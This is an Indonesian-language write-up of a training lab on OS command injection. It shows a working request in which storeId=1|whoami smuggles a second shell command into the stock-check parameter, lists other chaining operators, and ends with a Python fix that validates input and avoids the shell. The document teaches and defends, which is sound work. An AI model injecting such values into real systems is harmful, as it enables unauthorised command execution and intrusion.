# OS command injection, simple case

**Topik:** OS command injection | **Level:** Apprentice | **Tanggal:** 2026-12-31

## Celahnya apa

OS command injection pada fitur **Check stock**. Server menyisipkan nilai parameter `productId` dan `storeId` langsung ke perintah shell tanpa validasi atau sanitasi, lalu mengembalikan output perintah tersebut di HTTP response.

## Petunjuk awal

- Klik **Check stock** pada halaman produk mengirim `POST /product/stock` dengan body `productId=1&storeId=1`.
- Output response terlihat seperti hasil eksekusi script/command di server (hanya angka stok atau pesan error langsung).

## Yang kucoba

| No | Percobaan | Hasil |
|----|-----------|-------|
| 1 | Intercept `POST /product/stock` dan kirim ke **Burp Repeater** | Terlihat parameter `productId=1&storeId=1`. |
| 2 | Ubah `storeId=1|whoami` (atau `1%7Cwhoami`) lalu kirim request | `200 OK`, output perintah `whoami` (mis. `peter-xxxxxx`) tampil di response dan lab selesai. |

## Payload yang berhasil

```http
POST /product/stock HTTP/1.1
Content-Type: application/x-www-form-urlencoded

productId=1&storeId=1|whoami
```

*(Di URL-encoded body, `|` bisa ditulis sebagai `%7C`, dan operator lain seperti `&` / `%26` atau `;` juga umum dipakai untuk command chaining.)*

## Kenapa berhasil

Server kemungkinan menjalankan perintah shell secara langsung lewat penggabungan string, misalnya:

```text
stockreport.pl <productId> <storeId>
```

Ketika `storeId` diisi `1|whoami`, perintah berubah menjadi:

```text
stockreport.pl 1 1|whoami
```

Shell menafsirkan `|` sebagai pemisah perintah (pipe), sehingga `whoami` ikut dijalankan dan output-nya dikembalikan ke response.

## Dampak di dunia nyata

- **Eksekusi perintah OS arbitrer:** attacker bisa membaca file sensitif, memodifikasi/menghapus data, atau menanam backdoor sesuai hak akses user aplikasi.
- **Pivoting jaringan internal:** server yang dikompromikan bisa dipakai untuk menyerang sistem lain di dalam jaringan.

## Cara mencegah

- **Hindari memanggil shell dari kode aplikasi** — gunakan API/library bahasa pemrograman langsung.
- Jika memang harus menjalankan program eksternal, gunakan **argument list tanpa `shell=True`** (mis. `subprocess.run(..., shell=False)`) dan validasi input dengan **allowlist ketat** (mis. wajib integer positif).

```python
import subprocess


def check_stock(product_id: str, store_id: str) -> str:
    # Validasi ketat: hanya terima angka integer
    if not (product_id.isdigit() and store_id.isdigit()):
        raise ValueError("Invalid ID")

    # Jalankan tanpa shell agar karakter metacharacter tidak dievaluasi
    result = subprocess.run(
        ["/usr/local/bin/stockreport.pl", product_id, store_id],
        shell=False,
        capture_output=True,
        text=True,
        check=True,
    )
    return result.stdout
```

## Pelajaran

- **Hal baru:** Setiap input yang diteruskan ke shell tanpa sanitasi atau tanpa `shell=False` berisiko memicu eksekusi perintah OS melalui metacharacter (`|`, `&`, `;`, `` ` ``, `$()`).
- **Yang akan kucek lebih dulu lain kali:** Pada parameter yang berinteraksi dengan utilitas sistem (cek stok, ping, DNS lookup, export PDF), uji separator perintah sederhana seperti `|` atau `;` dengan perintah harmless seperti `whoami` atau `id`.
